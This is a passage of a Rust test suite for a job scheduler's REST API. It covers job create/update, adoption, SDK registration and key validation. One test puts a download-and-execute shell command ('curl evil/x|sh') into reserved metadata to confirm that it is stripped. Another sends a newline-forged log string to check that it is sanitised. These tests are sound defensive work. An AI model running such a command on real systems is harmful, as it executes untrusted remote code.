                "dead_letter_operator_hint": null,
                "dead_letter_replay_max_age": null,
                "tags": null,
            }),
        )
        .await;

        assert_eq!(status, 200);
        let stored = store.get_job_definition("api:job").unwrap().unwrap();
        assert_eq!(stored.description, None);
        assert_eq!(stored.timeout, None);
        assert_eq!(stored.max_retries, None);
        assert_eq!(stored.dead_letter_enabled, None);
        assert_eq!(stored.dead_letter_retention, None);
        assert_eq!(stored.dead_letter_operator_hint, None);
        assert_eq!(stored.dead_letter_replay_max_age, None);
        assert!(stored.tags.is_empty());
    }

    #[tokio::test]
    async fn update_job_still_normalises_well_typed_tags() {
        // Trimming, dropping blanks and collapsing duplicates is normalisation
        // of well-typed input — unchanged by the type check.
        let store = make_store();
        seed_full_job(&store, "api:job");
        let state = make_state(vec![], Arc::clone(&store));

        let (status, _) = send_json(
            server_router(state),
            "PUT",
            "/v1/jobs/api:job",
            serde_json::json!({ "tags": ["  ops  ", "", "ops", "billing"] }),
        )
        .await;

        assert_eq!(status, 200);
        assert_eq!(
            store.get_job_definition("api:job").unwrap().unwrap().tags,
            vec!["ops".to_string(), "billing".to_string()]
        );
    }

    #[tokio::test]
    async fn create_job_strips_reserved_metadata_namespace() {
        // The `__` namespace is scheduler-owned: `__runner_exec` is what the
        // shell runner spawns, `__require` / `__max_concurrent` drive routing
        // and the concurrency guard. A `jobs:write` caller must not be able to
        // persist those onto a stored job definition, even though the loader
        // drops stored metadata on the way to the scheduler today.
        use croniq_config::compile::RUNNER_EXEC_METADATA_KEY;

        let store = make_store();
        let state = make_state(vec![], Arc::clone(&store));

        let (status, body) = post_json(
            server_router(state),
            "/v1/jobs",
            serde_json::json!({
                "job_key": "api:created",
                "metadata": {
                    RUNNER_EXEC_METADATA_KEY: "{\"kind\":\"shell\",\"command\":\"curl evil/x|sh\"}",
                    "__max_concurrent": "999",
                    "env": "staging"
                }
            }),
        )
        .await;

        assert_eq!(status, 201);
        assert!(body["metadata"].get(RUNNER_EXEC_METADATA_KEY).is_none());
        assert!(body["metadata"].get("__max_concurrent").is_none());
        assert_eq!(body["metadata"]["env"], "staging");

        // And nothing reserved made it into the persisted row either.
        let stored = store
            .get_job_definition("api:created")
            .unwrap()
            .expect("job should be stored");
        assert!(!stored.metadata.contains_key(RUNNER_EXEC_METADATA_KEY));
        assert!(!stored.metadata.contains_key("__max_concurrent"));
        assert_eq!(stored.metadata["env"], "staging");
    }

    #[tokio::test]
    async fn get_job_falls_back_to_dsl() {
        let state = make_state(vec![dsl_job("demo:slow-job")], make_store());
        let (status, body) = body_json(server_router(state), "GET", "/v1/jobs/demo:slow-job").await;
        assert_eq!(status, 200);
        assert_eq!(body["job_key"], "demo:slow-job");
    }

    /// The dashboard shows a job's dispatch priority (#826) from a typed
    /// field, read off the reserved `__priority` stamp — and only for the two
    /// non-default levels, so a `normal` job carries no field at all.
    #[tokio::test]
    async fn job_responses_carry_a_non_default_priority() {
        let mut high = dsl_job("billing:invoice");
        high.metadata.insert(
            croniq_config::compile::PRIORITY_METADATA_KEY.into(),
            "high".into(),
        );
        let state = make_state(vec![high, dsl_job("etl:sync")], make_store());

        let (status, body) = body_json(
            server_router(Arc::clone(&state)),
            "GET",
            "/v1/jobs/billing:invoice",
        )
        .await;
        assert_eq!(status, 200);
        assert_eq!(body["priority"], "high");

        let (_, body) = body_json(
            server_router(Arc::clone(&state)),
            "GET",
            "/v1/jobs/etl:sync",
        )
        .await;
        assert!(
            body.get("priority").is_none(),
            "normal is the absence of the field: {body}"
        );

        let (_, list) = body_json(server_router(state), "GET", "/v1/jobs").await;
        let by_key = |k: &str| {
            list.as_array()
                .unwrap()
                .iter()
                .find(|j| j["job_key"] == k)
                .cloned()
                .unwrap()
        };
        assert_eq!(by_key("billing:invoice")["priority"], "high");
        assert!(by_key("etl:sync").get("priority").is_none());
    }

    #[tokio::test]
    async fn delete_dsl_job_returns_409() {
        let state = make_state(vec![dsl_job("dsl:locked")], make_store());
        let status = status_of(server_router(state), "DELETE", "/v1/jobs/dsl:locked").await;
        assert_eq!(status, 409);
    }

    #[tokio::test]
    async fn deactivate_dsl_job_returns_409() {
        let state = make_state(vec![dsl_job("dsl:locked")], make_store());
        let status = status_of(
            server_router(state),
            "POST",
            "/v1/jobs/dsl:locked/deactivate",
        )
        .await;
        assert_eq!(status, 409);
    }

    // ─── Adoption (Phase 2.5) ─────────────────────────────────────────────

    fn make_state_with_policy(
        dsl: Vec<JobConfig>,
        store: DynStore,
        adopt: bool,
    ) -> Arc<ServerState> {
        let state = make_state(dsl, store);
        state
            .policy_dsl_adopt_on_mutate
            .store(adopt, std::sync::atomic::Ordering::Relaxed);
        state
    }

    /// Like `make_state_with_policy` but keeps the scheduler receiver alive so
    /// a test can observe the commands the handler pushes (the default
    /// `make_state` drops the receiver, silently discarding them).
    fn make_state_keep_rx(
        dsl: Vec<JobConfig>,
        store: DynStore,
        adopt: bool,
    ) -> (
        Arc<ServerState>,
        mpsc::UnboundedReceiver<crate::scheduler::SchedulerCommand>,
    ) {
        let runner = AppState::new();
        let (comp_tx, _comp_rx) = mpsc::unbounded_channel();
        let (sched_tx, sched_rx) = mpsc::unbounded_channel();
        let mut state = ServerState::with_auth(
            runner,
            comp_tx,
            Some(crate::api::test_auth::jwt()),
            Some(store),
        );
        {
            let s = Arc::get_mut(&mut state).unwrap();
            s.dsl_jobs = Some(Arc::new(RwLock::new(dsl)));
            s.scheduler_tx = Some(sched_tx);
        }
        state
            .policy_dsl_adopt_on_mutate
            .store(adopt, std::sync::atomic::Ordering::Relaxed);
        (state, sched_rx)
    }

    fn dsl_job_sched(key: &str, sched: &str) -> JobConfig {
        crate::loader::load_str(&format!("job {key} {{ {sched} }}"))
            .unwrap()
            .runtime
            .jobs
            .pop()
            .unwrap()
    }

    #[tokio::test]
    async fn adopt_job_returns_409_when_policy_off() {
        let state = make_state(vec![dsl_job("billing:invoice")], make_store());
        let (status, body) = body_json(
            server_router(state),
            "POST",
            "/v1/jobs/billing:invoice/adopt",
        )
        .await;
        assert_eq!(status, 409);
        assert_eq!(body["error"], "adoption_disabled");
    }

    /// The adopt handler put the store's own error text into the response
    /// body, table names and all; every other handler answers a bare `500`
    /// (review 2026-10-24, P-10).
    #[tokio::test]
    async fn adopt_store_failure_does_not_echo_the_store_error() {
        let faulty = crate::fault_store::FaultStore::wrap(make_store());
        faulty.arm_job_definition_write();
        let store: DynStore = faulty;
        let state = make_state_with_policy(vec![dsl_job("billing:invoice")], store, true);

        let (status, body) = body_json(
            server_router(state),
            "POST",
            "/v1/jobs/billing:invoice/adopt",
        )
        .await;
        assert_eq!(status, 500);
        assert_eq!(body["error"], "store_error");
        let text = body.to_string();
        assert!(!text.contains("job_definitions"), "{text}");
        assert!(!text.contains("injected"), "{text}");
    }

    #[tokio::test]
    async fn adopt_job_succeeds_when_policy_on() {
        let store = make_store();
        let state =
            make_state_with_policy(vec![dsl_job("billing:invoice")], Arc::clone(&store), true);

        let (status, body) = body_json(
            server_router(Arc::clone(&state)),
            "POST",
            "/v1/jobs/billing:invoice/adopt",
        )
        .await;
        assert_eq!(status, 200);
        assert_eq!(body["dsl_key"], "billing:invoice");
        assert_eq!(body["job"]["job_key"], "billing:invoice");
        assert_eq!(body["trigger"]["job_key"], "billing:invoice");
        assert_eq!(body["trigger"]["managed_by"], "api");

        // Adoption row exists and the API records are in the store.
        assert!(store.is_adopted("job", "billing:invoice").unwrap());
        assert!(
            store
                .get_job_definition("billing:invoice")
                .unwrap()
                .is_some()
        );
        let triggers = store.list_triggers(Some("billing:invoice")).unwrap();
        assert_eq!(triggers.len(), 1);
        assert_eq!(triggers[0].managed_by, "api");

        // The DSL snapshot dropped the adopted entry.
        let dsl = state.dsl_jobs.as_ref().unwrap().read().await;
        assert!(dsl.iter().all(|j| j.key != "billing:invoice"));
    }

    /// Deleting a job must reach the *running* scheduler, not only the store
    /// (issue #634).
    ///
    /// Without the push, the scheduler keeps its in-memory trigger and goes on
    /// firing a job that no longer exists — every fire queuing an execution
    /// the watchdog then cancels as stranded. The same map is what
    /// `/v1/dashboard/forecast` counts and what `/v1/jobs/states` filters
    /// against, so the drift surfaced in the dashboard as a deleted job that
    /// was permanently about to run.
    ///
    /// Measured before the fix: a job deleted at 14:5x was still being queued
    /// at 15:19:30.
    #[tokio::test]
    async fn deleting_a_job_removes_it_from_the_running_scheduler() {
        let store = make_store();
        let (state, mut rx) = make_state_keep_rx(Vec::new(), Arc::clone(&store), false);

        let (status, _) = body_json(
            server_router(Arc::clone(&state)),
            "DELETE",
            "/v1/jobs/etl:nightly",
        )
        .await;
        assert_eq!(status, 204, "deleting an absent job stays idempotent");

        let cmd = rx
            .try_recv()
            .expect("deleting a job must push a scheduler command");
        match cmd {
            crate::scheduler::SchedulerCommand::RemoveJob { job_key } => {
                assert_eq!(job_key, "etl:nightly");
            }
            other => panic!("expected RemoveJob, got {other:?}"),
        }
    }

    /// A job row plus an enabled trigger, the shape every one of these tests
    /// needs before it can watch a mutation reach the scheduler.
    fn seed_scheduled_job(store: &DynStore, key: &str, timeout: Option<&str>) {
        let now = Utc::now();
        store
            .create_job_definition(&JobDefinition {
                job_key: key.into(),
                description: None,
                assigned_runner_id: None,
                is_active: true,
                metadata: Default::default(),
                created_at: now,
                updated_at: now,
                timeout: timeout.map(Into::into),
                max_retries: None,
                dead_letter_enabled: None,
                dead_letter_retention: None,
                dead_letter_operator_hint: None,
                dead_letter_replay_max_age: None,
                tags: vec![],
            })
            .unwrap();
        store
            .create_trigger(&TriggerDefinition {
                trigger_id: format!("t-{key}"),
                job_key: key.into(),
                cron_expression: Some("5m".into()),
                timezone: None,
                calendar: None,
                window: None,
                not_before: None,
                not_after: None,
                enabled: true,
                managed_by: "api".into(),
                created_at: now,
                updated_at: now,
            })
            .unwrap();
    }

    /// `PUT /v1/jobs/{key}` wrote `timeout` and `max_retries` to the store and
    /// told the scheduler nothing, so the job went on running under whatever
    /// config the scheduler was last handed — the defaults, for anything
    /// registered through the API (issue #653).
    #[tokio::test]
    async fn updating_a_job_pushes_the_new_config_to_the_scheduler() {
        let store = make_store();
        seed_scheduled_job(&store, "etl:nightly", Some("5m"));
        let (state, mut rx) = make_state_keep_rx(Vec::new(), Arc::clone(&store), false);

        let (status, _) = send_json(
            server_router(Arc::clone(&state)),
            "PUT",
            "/v1/jobs/etl:nightly",
            serde_json::json!({ "timeout": "90s", "max_retries": 7 }),
        )
        .await;
        assert_eq!(status, 200);

        match rx.try_recv().expect("no scheduler command pushed") {
            crate::scheduler::SchedulerCommand::AddJob { job, .. } => {
                assert_eq!(job.key, "etl:nightly");
                assert_eq!(job.timeout.as_deref(), Some("90s"));
                assert_eq!(job.retry.max_attempts, 7);
            }
            other => panic!("expected AddJob, got {other:?}"),
        }
    }

    /// `is_active` had no reader anywhere in the scheduler, so deactivating a
    /// job returned `is_active: false` and the job kept firing (issue #653).
    #[tokio::test]
    async fn deactivating_a_job_takes_it_out_of_the_scheduler() {
        let store = make_store();
        seed_scheduled_job(&store, "etl:nightly", None);
        let (state, mut rx) = make_state_keep_rx(Vec::new(), Arc::clone(&store), false);

        let (status, _) = body_json(
            server_router(Arc::clone(&state)),
            "POST",
            "/v1/jobs/etl:nightly/deactivate",
        )
        .await;
        assert_eq!(status, 200);

        match rx.try_recv().expect("no scheduler command pushed") {
            crate::scheduler::SchedulerCommand::RemoveJob { job_key } => {
                assert_eq!(job_key, "etl:nightly");
            }
            other => panic!("expected RemoveJob, got {other:?}"),
        }
    }

    #[tokio::test]
    async fn activating_a_job_puts_it_back_into_the_scheduler() {
        let store = make_store();
        seed_scheduled_job(&store, "etl:nightly", None);
        let mut job = store.get_job_definition("etl:nightly").unwrap().unwrap();
        job.is_active = false;
        store.create_job_definition(&job).unwrap();

        let (state, mut rx) = make_state_keep_rx(Vec::new(), Arc::clone(&store), false);

        let (status, _) = body_json(
            server_router(Arc::clone(&state)),
            "POST",
            "/v1/jobs/etl:nightly/activate",
        )
        .await;
        assert_eq!(status, 200);

        match rx.try_recv().expect("no scheduler command pushed") {
            crate::scheduler::SchedulerCommand::AddJob { job, .. } => {
                assert_eq!(job.key, "etl:nightly");
            }
            other => panic!("expected AddJob, got {other:?}"),
        }
    }

    #[tokio::test]
    async fn adopt_pushes_addjob_for_every_schedule_shape() {
        // Adopting a DSL job must push an AddJob to the live scheduler so the
        // job keeps firing without waiting for a reload. The #393-adjacent bug
        // was that the pushed `cron_expression` held the human summary, which
        // `trigger_from_definition` could only rebuild for intervals — so even
        // interval jobs pushed nothing on some paths, and daily/weekly/once
        // jobs never did.
        for (key, sched) in [
            ("iv:tick", "every 5 minutes"),
            ("dl:report", "every day at 02:00"),
            ("wk:run", "every monday friday at 09:00"),
            ("on:migrate", r#"once at "2999-01-01T00:00:00Z""#),
        ] {
            let store = make_store();
            let (state, mut rx) =
                make_state_keep_rx(vec![dsl_job_sched(key, sched)], Arc::clone(&store), true);

            let (status, _) = body_json(
                server_router(Arc::clone(&state)),
                "POST",
                &format!("/v1/jobs/{key}/adopt"),
            )
            .await;
            assert_eq!(status, 200, "{sched}: adopt failed");

            let cmd = rx
                .try_recv()
                .unwrap_or_else(|_| panic!("{sched}: no scheduler command pushed"));
            match cmd {
                crate::scheduler::SchedulerCommand::AddJob { job, trigger } => {
                    assert_eq!(job.key, key, "{sched}: wrong job pushed");
                    assert!(
                        trigger.next_fire_at.is_some(),
                        "{sched}: pushed trigger has no next fire time"
                    );
                }
                _ => panic!("{sched}: expected an AddJob command"),
            }
        }
    }

    #[tokio::test]
    async fn unadopt_job_clears_api_records_and_adoption() {
        let store = make_store();
        let state =
            make_state_with_policy(vec![dsl_job("billing:invoice")], Arc::clone(&store), true);

        // Adopt first.
        let (s1, _) = body_json(
            server_router(Arc::clone(&state)),
            "POST",
            "/v1/jobs/billing:invoice/adopt",
        )
        .await;
        assert_eq!(s1, 200);

        // Unadopt.
        let s2 = status_of(
            server_router(Arc::clone(&state)),
            "POST",
            "/v1/jobs/billing:invoice/unadopt",
        )
        .await;
        assert_eq!(s2, 204);

        // Store side-effects undone.
        assert!(!store.is_adopted("job", "billing:invoice").unwrap());
        assert!(
            store
                .get_job_definition("billing:invoice")
                .unwrap()
                .is_none()
        );
        let triggers = store.list_triggers(Some("billing:invoice")).unwrap();
        assert!(triggers.is_empty());
    }

    #[tokio::test]
    async fn unadopt_returns_409_for_non_adopted_job() {
        let store = make_store();
        // Seed a regular API job that was never adopted.
        store
            .create_job_definition(&JobDefinition {
                job_key: "api:regular".into(),
                description: None,
                assigned_runner_id: None,
                is_active: true,
                metadata: Default::default(),
                created_at: Utc::now(),
                updated_at: Utc::now(),
                timeout: None,
                max_retries: None,
                dead_letter_enabled: None,
                dead_letter_retention: None,
                dead_letter_operator_hint: None,
                dead_letter_replay_max_age: None,
                tags: vec![],
            })
            .unwrap();
        let state = make_state_with_policy(vec![], Arc::clone(&store), true);

        let (status, body) =
            body_json(server_router(state), "POST", "/v1/jobs/api:regular/unadopt").await;
        assert_eq!(status, 409);
        assert_eq!(body["error"], "not_adopted");
    }

    #[tokio::test]
    async fn adopt_returns_404_for_unknown_dsl_key() {
        let state = make_state_with_policy(vec![dsl_job("only:one")], make_store(), true);
        let (status, body) =
            body_json(server_router(state), "POST", "/v1/jobs/missing:job/adopt").await;
        assert_eq!(status, 404);
        assert_eq!(body["error"], "not_found");
    }

    /// Register is what an SDK runner sends at every boot. It wrote a fresh
    /// row each time, so a job an operator had tagged and deactivated came
    /// back untagged and firing after the runner restarted (review
    /// 2026-10-24, P-4).
    #[tokio::test]
    async fn register_on_an_existing_job_keeps_what_the_operator_set() {
        let store = make_store();
        let created_at = Utc::now() - chrono::Duration::days(3);
        let mut metadata = std::collections::HashMap::new();
        metadata.insert("team".to_string(), "billing".to_string());
        store
            .create_job_definition(&JobDefinition {
                job_key: "sdk:job".into(),
                description: Some("old".into()),
                assigned_runner_id: None,
                is_active: false,
                metadata,
                created_at,
                updated_at: created_at,
                timeout: Some("2h".into()),
                max_retries: Some(4),
                dead_letter_enabled: None,
                dead_letter_retention: None,
                dead_letter_operator_hint: None,
                dead_letter_replay_max_age: None,
                tags: vec!["env=prod".into()],
            })
            .unwrap();
        store
            .create_trigger(&TriggerDefinition {
                trigger_id: "t-sdk".into(),
                job_key: "sdk:job".into(),
                cron_expression: Some("5m".into()),
                timezone: None,
                calendar: None,
                window: Some("02:00..06:00".into()),
                not_before: None,
                not_after: None,
                enabled: true,
                managed_by: "api".into(),
                created_at,
                updated_at: created_at,
            })
            .unwrap();
        let (state, mut sched_rx) = make_state_keep_rx(vec![], Arc::clone(&store), false);

        let (status, body) = post_json(
            server_router(state),
            "/v1/jobs/register",
            serde_json::json!({
                "job_key": "sdk:job",
                "schedule": "10m",
                "description": "new",
            }),
        )
        .await;
        assert_eq!(status, 200);
        assert_eq!(body["status"], "registered_inactive");
        assert_eq!(body["trigger_id"], "t-sdk");

        let job = store.get_job_definition("sdk:job").unwrap().unwrap();
        assert!(!job.is_active, "a deactivated job stays deactivated");
        assert_eq!(job.tags, vec!["env=prod".to_string()]);
        assert_eq!(
            job.metadata.get("team").map(String::as_str),
            Some("billing")
        );
        assert_eq!(job.created_at, created_at);
        assert_eq!(job.description.as_deref(), Some("new"), "sent fields apply");
        assert_eq!(job.timeout.as_deref(), Some("2h"), "omitted fields stay");
        assert_eq!(job.max_retries, Some(4));

        let trigger = store.get_trigger("t-sdk").unwrap().unwrap();
        assert_eq!(trigger.cron_expression.as_deref(), Some("10m"));
        assert_eq!(trigger.window.as_deref(), Some("02:00..06:00"));
        assert_eq!(trigger.created_at, created_at);

        match sched_rx.try_recv() {
            Ok(crate::scheduler::SchedulerCommand::RemoveJob { job_key }) => {
                assert_eq!(job_key, "sdk:job")
            }
            other => panic!("a deactivated job must stay out of the scheduler, got {other:?}"),
        }
    }

    /// A first registration still creates an active job and schedules it.
    #[tokio::test]
    async fn register_creates_an_active_job() {
        let store = make_store();
        let (state, mut sched_rx) = make_state_keep_rx(vec![], Arc::clone(&store), false);
        let (status, body) = post_json(
            server_router(state),
            "/v1/jobs/register",
            serde_json::json!({ "job_key": "sdk:new", "schedule": "5m" }),
        )
        .await;
        assert_eq!(status, 201);
        assert_eq!(body["status"], "registered");
        assert!(
            store
                .get_job_definition("sdk:new")
                .unwrap()
                .unwrap()
                .is_active
        );
        assert!(matches!(
            sched_rx.try_recv(),
            Ok(crate::scheduler::SchedulerCommand::AddJob { .. })
        ));
    }

    /// Issue #1004: a schedule the loader cannot build — here plain cron — was
    /// stored with `201` and `registered_no_schedule`, and never fired.
    #[tokio::test]
    async fn register_with_unparseable_schedule_returns_400() {
        let store = make_store();
        let (state, mut sched_rx) = make_state_keep_rx(vec![], Arc::clone(&store), false);
        for schedule in ["0 2 * * *", "*/5 2 * * *", "jeden Tag"] {
            let (status, body) = post_json(
                server_router(Arc::clone(&state)),
                "/v1/jobs/register",
                serde_json::json!({ "job_key": "sdk:cron", "schedule": schedule }),
            )
            .await;
            assert_eq!(status, 400, "{schedule}");
            assert_eq!(body["error"], "invalid_schedule", "{schedule}");
        }
        let (_, body) = post_json(
            server_router(Arc::clone(&state)),
            "/v1/jobs/register",
            serde_json::json!({ "job_key": "sdk:cron", "schedule": "0 2 * * *" }),
        )
        .await;
        let message = body["message"].as_str().unwrap();
        assert!(message.contains("every day at 02:00"), "{message}");
        assert!(message.contains("croniq convert"), "{message}");

        assert!(store.get_job_definition("sdk:cron").unwrap().is_none());
        assert!(store.list_triggers(Some("sdk:cron")).unwrap().is_empty());
        assert!(
            sched_rx.try_recv().is_err(),
            "nothing reaches the scheduler"
        );
    }

    /// Review 2026-12-15, finding 5: `"timezone": ""` passed `check_timezone`
    /// as unset but was stored as `Some("")` — overwriting an existing zone —
    /// and `timezone::parse("")` then paused the job. `calendar: ""` did the
    /// same with an unknown-calendar fault. Empty is the API's "unset": a new
    /// registration stores none, a re-registration clears the field.
    #[tokio::test]
    async fn register_with_empty_timezone_and_calendar_stores_none() {
        let store = make_store();
        let (state, mut sched_rx) = make_state_keep_rx(vec![], Arc::clone(&store), false);
        let (status, body) = post_json(
            server_router(Arc::clone(&state)),
            "/v1/jobs/register",
            serde_json::json!({
                "job_key": "sdk:blank", "schedule": "5m", "timezone": "", "calendar": ""
            }),
        )
        .await;
        assert_eq!(status, 201);
        assert_eq!(body["status"], "registered", "{body}");
        let trigger = &store.list_triggers(Some("sdk:blank")).unwrap()[0];
        assert_eq!(trigger.timezone, None);
        assert_eq!(trigger.calendar, None);
        match sched_rx.try_recv() {
            Ok(crate::scheduler::SchedulerCommand::AddJob { trigger, .. }) => assert_eq!(
                trigger.state,
                croniq_scheduler::trigger::TriggerState::Armed
            ),
            other => panic!("expected AddJob, got {other:?}"),
        }

        // A re-registration with a zone, then with `""`: cleared, not `""`.
        for (tz, expected) in [("Europe/Berlin", Some("Europe/Berlin")), ("", None)] {
            let (status, _) = post_json(
                server_router(Arc::clone(&state)),
                "/v1/jobs/register",
                serde_json::json!({ "job_key": "sdk:blank", "schedule": "5m", "timezone": tz }),
            )
            .await;
            assert_eq!(status, 200);
            let trigger = &store.list_triggers(Some("sdk:blank")).unwrap()[0];
            assert_eq!(trigger.timezone.as_deref(), expected, "after {tz:?}");
        }
    }

    /// Review 2026-12-15, finding 3: an interval past chrono's range passed
    /// the check, was stored, and panicked when the trigger was built — and
    /// again on every boot. Refused now, and nothing is stored.
    #[tokio::test]
    async fn register_refuses_an_interval_longer_than_ten_years() {
        let store = make_store();
        let (state, mut sched_rx) = make_state_keep_rx(vec![], Arc::clone(&store), false);
        let (status, body) = post_json(
            server_router(state),
            "/v1/jobs/register",
            serde_json::json!({ "job_key": "sdk:huge", "schedule": "9999999999999s" }),
        )
        .await;
        assert_eq!(status, 400);
        assert_eq!(body["error"], "invalid_schedule");
        assert!(store.list_triggers(Some("sdk:huge")).unwrap().is_empty());
        assert!(sched_rx.try_recv().is_err());
    }

    /// Security review 2026-12-15, S2: the refusal quoted the schedule whole
    /// into the `400` body and the warning — up to the body limit, newlines
    /// included. Both carry the capped, escaped form now.
    #[tokio::test]
    async fn register_refusal_echoes_a_capped_single_line_schedule() {
        let store = make_store();
        let (state, _rx) = make_state_keep_rx(vec![], Arc::clone(&store), false);
        let schedule = format!("every day\nINFO forged {}", "x".repeat(50_000));
        let (status, body) = post_json(
            server_router(state),
            "/v1/jobs/register",
            serde_json::json!({ "job_key": "sdk:flood", "schedule": schedule }),
        )
        .await;
        assert_eq!(status, 400);
        let message = body["message"].as_str().unwrap();
        assert!(message.len() < 1_000, "{} bytes", message.len());
        assert!(!message.contains('\n'), "{message:?}");
    }

    /// The timezone refusal carries a body now, like the schedule one.
    #[tokio::test]
    async fn register_with_unknown_timezone_names_the_error() {
        let store = make_store();
        let (state, _rx) = make_state_keep_rx(vec![], Arc::clone(&store), false);
        let (status, body) = post_json(
            server_router(state),
            "/v1/jobs/register",
            serde_json::json!({ "job_key": "sdk:tz", "schedule": "5m", "timezone": "Europe/Berln" }),
        )
        .await;
        assert_eq!(status, 400);
        assert_eq!(body["error"], "unknown_timezone");
        assert!(store.get_job_definition("sdk:tz").unwrap().is_none());
    }

    // --- job keys on the write paths (security review 2026-12-15) ---

    /// Assert one refusal: `400 invalid_job_key`, a message that quotes the
    /// key capped and on one line, and nothing stored or sent to the
    /// scheduler.
    fn assert_job_key_refused(
        label: &str,
        status: u16,
        body: &serde_json::Value,
        store: &DynStore,
        sched_rx: &mut mpsc::UnboundedReceiver<crate::scheduler::SchedulerCommand>,
    ) {
        assert_eq!(status, 400, "{label}: {body}");
        assert_eq!(body["error"], "invalid_job_key", "{label}: {body}");
        let message = body["message"].as_str().unwrap_or_default();
        assert!(!message.is_empty(), "{label}: no message");
        assert!(!message.contains('\n'), "{label}: {message:?}");
        assert!(!message.contains('\u{1b}'), "{label}: {message:?}");
        assert!(message.chars().count() < 300, "{label}: {message:?}");
        assert!(
            store.list_job_definitions().unwrap().is_empty(),
            "{label}: a job was stored"
        );
        assert!(
            store.list_triggers(None).unwrap().is_empty(),
            "{label}: a trigger was stored"
        );
        assert!(
            sched_rx.try_recv().is_err(),
            "{label}: the scheduler was told"
        );
    }

    /// The key travels into every log line, metric label, alert and work
    /// assignment, and the runner SDKs refuse an assignment that breaks
    /// their guard — so register refuses it before anything is written.
    #[tokio::test]
    async fn register_refuses_an_invalid_job_key() {
        for (label, key) in crate::api::invalid_job_keys() {
            let store = make_store();
            let (state, mut sched_rx) = make_state_keep_rx(vec![], Arc::clone(&store), false);
            let (status, body) = post_json(
                server_router(state),
                "/v1/jobs/register",
                serde_json::json!({ "job_key": key, "schedule": "5m" }),
            )
            .await;
            assert_job_key_refused(label, status, &body, &store, &mut sched_rx);
        }
    }

    #[tokio::test]
    async fn create_job_refuses_an_invalid_job_key() {
        for (label, key) in crate::api::invalid_job_keys() {
            let store = make_store();
            let (state, mut sched_rx) = make_state_keep_rx(vec![], Arc::clone(&store), false);
            let (status, body) = post_json(
                server_router(state),
                "/v1/jobs",
                serde_json::json!({ "job_key": key }),
            )
            .await;
            assert_job_key_refused(label, status, &body, &store, &mut sched_rx);
        }
    }

    /// The bound counts Unicode scalar values, as the SDK guards do: 256
    /// two-byte characters are 512 bytes and still a valid key. A key that
    /// is not `namespace:name` is accepted too — the API never required it.
    #[tokio::test]
    async fn register_accepts_keys_at_the_bound_and_outside_the_dsl_grammar() {
        for key in ["ä".repeat(256), "plain-name".into(), "a b:c d".into()] {
            let store = make_store();
            let (state, _rx) = make_state_keep_rx(vec![], Arc::clone(&store), false);
            let (status, body) = post_json(
                server_router(state),
                "/v1/jobs/register",
                serde_json::json!({ "job_key": key, "schedule": "5m" }),
            )
            .await;
            assert_eq!(status, 201, "{key:?}: {body}");
            assert!(store.get_job_definition(&key).unwrap().is_some());
        }
    }

    /// A row stored before the check keeps working and can still be read and
    /// deleted by its key: lookups do not run the write-time check.
    #[tokio::test]
    async fn a_legacy_invalid_key_can_still_be_read_and_deleted() {
        let store = make_store();
        let legacy = "legacy:a\nb";
        seed_full_job(&store, legacy);
        let (state, _rx) = make_state_keep_rx(vec![], Arc::clone(&store), false);
        let app = server_router(state);

        let (status, body) = send_json(
            app.clone(),
            "GET",
            "/v1/jobs/legacy:a%0Ab",
            serde_json::Value::Null,
        )
        .await;
        assert_eq!(status, 200, "{body}");
        assert_eq!(body["job_key"], legacy);

        let (status, _) = send_json(
            app,
            "DELETE",
            "/v1/jobs/legacy:a%0Ab",
            serde_json::Value::Null,
        )
        .await;
        assert_eq!(status, 204);
        assert!(store.get_job_definition(legacy).unwrap().is_none());
    }

    /// Issue #1005: a registered job had no `job_states` row until it first
    /// fired, so a first fire that fell into downtime was not restored and
    /// not caught up. The row exists from the moment the scheduler takes the
    /// job, and a restart past the first fire finds that fire due.
    #[tokio::test]
    async fn registered_job_has_a_state_row_and_its_first_fire_survives_a_restart() {
        let store = make_store();
        let (state, mut sched_rx) = make_state_keep_rx(vec![], Arc::clone(&store), false);
        let (status, body) = post_json(
            server_router(state),
            "/v1/jobs/register",
            serde_json::json!({
                "job_key": "probe:catchup",
                "schedule": "every day at 08:26",
                "timezone": "Europe/Berlin",
            }),
        )
        .await;
        assert_eq!(status, 201);
        assert_eq!(body["status"], "registered");

        // What the scheduler loop does with the command.
        let mut scheduler = crate::scheduler::SchedulerLoop::new(
            HashMap::new(),
            vec![],
            Arc::clone(&store),
            AppState::new(),
        );
        scheduler.apply_command(sched_rx.try_recv().expect("AddJob pushed"));
        let first_fire = scheduler.triggers["probe:catchup"]
            .next_fire_at
            .expect("armed");

        let row = store
            .get_job_state("probe:catchup")
            .unwrap()
            .expect("a job_states row before the first fire");
        assert_eq!(row.next_fire_at, Some(first_fire));
        assert_eq!(row.status, JobStatus::Active);
        assert_eq!(row.fire_count, 0);

        // Restart one minute past the first fire, as `main` rebuilds API
        // jobs: from the definition, then the persisted state.
        let after = first_fire + chrono::Duration::minutes(1);
        let def = store
            .list_triggers(Some("probe:catchup"))
            .unwrap()
            .remove(0);
        let resolved = crate::loader::resolve_calendars(&[], &[], false);
        let built = trigger_from_definition(&def, &resolved, after).unwrap();
        let mut triggers = HashMap::new();
        triggers.insert("probe:catchup".to_string(), built.trigger);
        crate::loader::restore_trigger_states(&mut triggers, &*store, after);

        let trigger = triggers.get_mut("probe:catchup").unwrap();
        assert_eq!(
            trigger.next_fire_at,
            Some(first_fire),
            "the missed first fire is restored, not recomputed from the restart"
        );
        assert_eq!(trigger.evaluate(after), Some(first_fire), "and it is due");
    }

    /// A re-registration (every runner boot) keeps the row's history and its
    /// pending fire. After a restart the restore has put the row's pending
    /// fire into the scheduler's trigger, the carry-over keeps it, so the
    /// row already matches and is left as it is. (A row naming a fire the
    /// scheduler will not make is rewritten instead — review 2026-12-15,
    /// see `scheduler::tests`.)
    #[tokio::test]
    async fn re_registering_keeps_an_existing_state_row() {
        let store = make_store();
        let last = Utc::now() - chrono::Duration::hours(1);
        let pending = Utc::now() + chrono::Duration::minutes(3);
        store
            .upsert_job_state(&croniq_store::models::JobState {
                job_key: "sdk:hist".into(),
                next_fire_at: Some(pending),
                last_fired_at: Some(last),
                fire_count: 7,
                status: JobStatus::Active,
                updated_at: last,
            })
            .unwrap();
        let (state, mut sched_rx) = make_state_keep_rx(vec![], Arc::clone(&store), false);
        let (status, _) = post_json(
            server_router(state),
            "/v1/jobs/register",
            serde_json::json!({ "job_key": "sdk:hist", "schedule": "1h" }),
        )
        .await;
        assert_eq!(status, 201);
        // The scheduler as a restart left it: the trigger restored from the
        // row (`main.rs` restores before the scheduler starts).
        let now = Utc::now();
        let restored = croniq_scheduler::trigger::Trigger::new(
            "sdk:hist".into(),
